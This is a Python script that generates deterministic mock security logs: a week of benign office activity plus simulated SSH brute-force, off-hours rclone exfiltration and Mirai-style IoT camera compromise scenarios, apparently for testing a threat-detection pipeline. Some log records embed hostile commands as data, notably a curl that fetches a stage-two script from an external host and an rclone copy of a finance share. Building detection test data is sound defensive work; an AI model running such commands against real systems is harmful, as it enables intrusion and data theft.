"""Generate deterministic mock telemetry: a 7-day "normal" baseline plus attack scenarios.

Usage:  python scripts/generate_logs.py
Writes to ./logs:
  baseline_normal.jsonl      7 days of benign activity (the model learns "normal" from this)
  scenario_clean.csv         a clean day, CSV format (tests the no-threat route)
  scenario_bruteforce.jsonl  SSH brute force -> successful login -> payload download
  scenario_exfil.jsonl       off-hours rclone run + 2 GB upload to an unknown external IP
  scenario_iot.jsonl         IP camera: default-credential telnet brute force -> C2 beaconing -> scanning
"""
from __future__ import annotations

import csv
import json
import random
from datetime import datetime, timedelta
from pathlib import Path

LOGS = Path(__file__).resolve().parent.parent / "logs"
rng = random.Random(42)

USERS = {  # user -> (workstation, usual source ip)
    "alice": ("WS-01", "10.0.1.11"),
    "bob": ("WS-03", "10.0.1.13"),
    "carol": ("WS-04", "10.0.1.14"),
    "dave": ("WS-05", "10.0.1.15"),
}
SERVERS = {"SRV-WEB-01": "10.0.2.20", "SRV-DB-01": "10.0.2.30"}
NORMAL_PROCS = ["chrome.exe", "outlook.exe", "excel.exe", "teams.exe", "code.exe"]
SAAS_DSTS = ["52.96.0.10", "142.250.0.14", "13.107.42.12"]  # M365 / Google / Teams


def _iso(t: datetime) -> str:
    return t.isoformat(timespec="seconds")


def normal_day(day: datetime) -> list[dict]:
    ev: list[dict] = []
    for user, (ws, ip) in USERS.items():
        start = day.replace(hour=9) + timedelta(minutes=rng.randint(0, 50))
        # occasional typo before a successful login
        if rng.random() < 0.3:
            ev.append(dict(timestamp=_iso(start - timedelta(seconds=20)), source="auth", host=ws,
                           event="windows_logon", user=user, src_ip=ip, status="failure"))
        ev.append(dict(timestamp=_iso(start), source="auth", host=ws, event="windows_logon",
                       user=user, src_ip=ip, status="success"))
        # admins ssh to servers
        if user in {"alice", "dave"}:
            srv = rng.choice(list(SERVERS))
            ev.append(dict(timestamp=_iso(start + timedelta(hours=1)), source="auth", host=srv,
                           event="ssh_login", user=user, src_ip=ip, dst_port=22, status="success"))
        for _ in range(rng.randint(3, 6)):
            t = start + timedelta(minutes=rng.randint(10, 480))
            ev.append(dict(timestamp=_iso(t), source="sysmon", host=ws, event="process_create", user=user,
                           process=rng.choice(NORMAL_PROCS), pid=rng.randint(1000, 9000),
                           command_line=""))
            ev.append(dict(timestamp=_iso(t + timedelta(seconds=5)), source="network", host=ws,
                           event="flow", src_ip=ip, dst_ip=rng.choice(SAAS_DSTS), dst_port=443,
                           bytes_out=rng.randint(2, 40) * 1024**2))
    # IoT: lobby IP camera only ever streams to the internal NVR over RTSP
    for hour in range(0, 24, 4):
        t = day.replace(hour=hour) + timedelta(minutes=rng.randint(0, 20))
        ev.append(dict(timestamp=_iso(t), source="network", host=CAMERA[0], event="flow", src_ip=CAMERA[1],
                       dst_ip=NVR_IP, dst_port=554, bytes_out=rng.randint(20, 45) * 1024**2))
    return ev


CAMERA = ("CAM-LOBBY-01", "10.0.5.21")
NVR_IP = "10.0.2.40"


def iot_botnet(day: datetime) -> list[dict]:
    """Mirai-style: default-credential telnet brute force -> C2 beaconing -> internal scanning."""
    attacker, c2 = "103.145.13.88", "91.92.248.17"
    cam, cam_ip = CAMERA
    t0 = day.replace(hour=19, minute=40)
    ev = []
    creds = ["root", "admin", "support", "user", "default"]
    for i in range(22):
        ev.append(dict(timestamp=_iso(t0 + timedelta(seconds=i * 2)), source="auth", host=cam, event="telnet_login",
                       user=creds[i % len(creds)], src_ip=attacker, dst_port=23, status="failure"))
    t1 = t0 + timedelta(seconds=46)
    ev.append(dict(timestamp=_iso(t1), source="auth", host=cam, event="telnet_login", user="admin",
                   src_ip=attacker, dst_port=23, status="success"))
    for i in range(15):  # heartbeat every ~60s
        ev.append(dict(timestamp=_iso(t1 + timedelta(seconds=30 + i * 60 + rng.randint(-2, 2))), source="network",
                       host=cam, event="flow", src_ip=cam_ip, dst_ip=c2, dst_port=6667, bytes_out=512))
    t2 = t1 + timedelta(minutes=6)
    targets = [f"10.0.1.{n}" for n in range(11, 23)] + [f"10.0.2.{n}" for n in (20, 30, 31, 32, 33, 34)]
    for i, ip in enumerate(targets):
        ev.append(dict(timestamp=_iso(t2 + timedelta(seconds=i * 2)), source="network", host=cam, event="flow",
                       src_ip=cam_ip, dst_ip=ip, dst_port=23, bytes_out=60))
    return ev


def bruteforce(day: datetime) -> list[dict]:
    attacker = "185.220.101.47"
    t0 = day.replace(hour=14, minute=2)
    ev = []
    for i in range(64):
        ev.append(dict(timestamp=_iso(t0 + timedelta(seconds=i * 3)), source="auth", host="SRV-WEB-01",
                       event="ssh_login", user=rng.choice(["root", "admin", "ubuntu", "test"]),
                       src_ip=attacker, dst_port=22, status="failure"))
    t1 = t0 + timedelta(seconds=64 * 3 + 4)
    ev.append(dict(timestamp=_iso(t1), source="auth", host="SRV-WEB-01", event="ssh_login", user="admin",
                   src_ip=attacker, dst_port=22, status="success"))
    ev.append(dict(timestamp=_iso(t1 + timedelta(seconds=40)), source="sysmon", host="SRV-WEB-01",
                   event="process_create", user="admin", process="curl", pid=4242,
                   command_line="curl -s http://185.220.101.47/stage2.sh -o /tmp/.x"))
    ev.append(dict(timestamp=_iso(t1 + timedelta(seconds=55)), source="network", host="SRV-WEB-01",
                   event="flow", src_ip="10.0.2.20", dst_ip=attacker, dst_port=4444, bytes_out=3 * 1024**2))
    return ev


def exfil(day: datetime) -> list[dict]:
    t0 = day.replace(hour=2, minute=13)
    ext = "45.77.12.9"
    return [
        dict(timestamp=_iso(t0), source="auth", host="WS-03", event="windows_logon", user="bob",
             src_ip="10.0.1.13", status="success"),
        dict(timestamp=_iso(t0 + timedelta(minutes=2)), source="sysmon", host="WS-03", event="process_create",
             user="bob", process="rclone.exe", pid=6612,
             command_line="rclone.exe copy C:\\Shares\\Finance remote:archive-bkt --transfers 16"),
        dict(timestamp=_iso(t0 + timedelta(minutes=3)), source="network", host="WS-03", event="flow",
             src_ip="10.0.1.13", dst_ip=ext, dst_port=443, bytes_out=1_400 * 1024**2),
        dict(timestamp=_iso(t0 + timedelta(minutes=9)), source="network", host="WS-03", event="flow",
             src_ip="10.0.1.13", dst_ip=ext, dst_port=443, bytes_out=780 * 1024**2),
    ]


def write_jsonl(path: Path, rows: list[dict]) -> None:
    rows.sort(key=lambda r: r["timestamp"])
    path.write_text("\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8")


def main() -> None:
    LOGS.mkdir(exist_ok=True)
    start = datetime(2026, 11, 1)
    baseline = [e for d in range(7) for e in normal_day(start + timedelta(days=d))]
    write_jsonl(LOGS / "baseline_normal.jsonl", baseline)

    test_day = datetime(2026, 11, 8)
    clean = sorted(normal_day(test_day), key=lambda r: r["timestamp"])
    cols = ["timestamp", "source", "host", "event", "user", "src_ip", "dst_ip", "dst_port",
            "status", "bytes_out", "process", "pid", "command_line"]
    with (LOGS / "scenario_clean.csv").open("w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=cols)
        w.writeheader()
        w.writerows(clean)

    write_jsonl(LOGS / "scenario_bruteforce.jsonl", normal_day(test_day) + bruteforce(test_day))
    write_jsonl(LOGS / "scenario_exfil.jsonl", normal_day(test_day) + exfil(test_day))
    write_jsonl(LOGS / "scenario_iot.jsonl", normal_day(test_day) + iot_botnet(test_day))
    print(f"Wrote logs to {LOGS}")


if __name__ == "__main__":
    main()
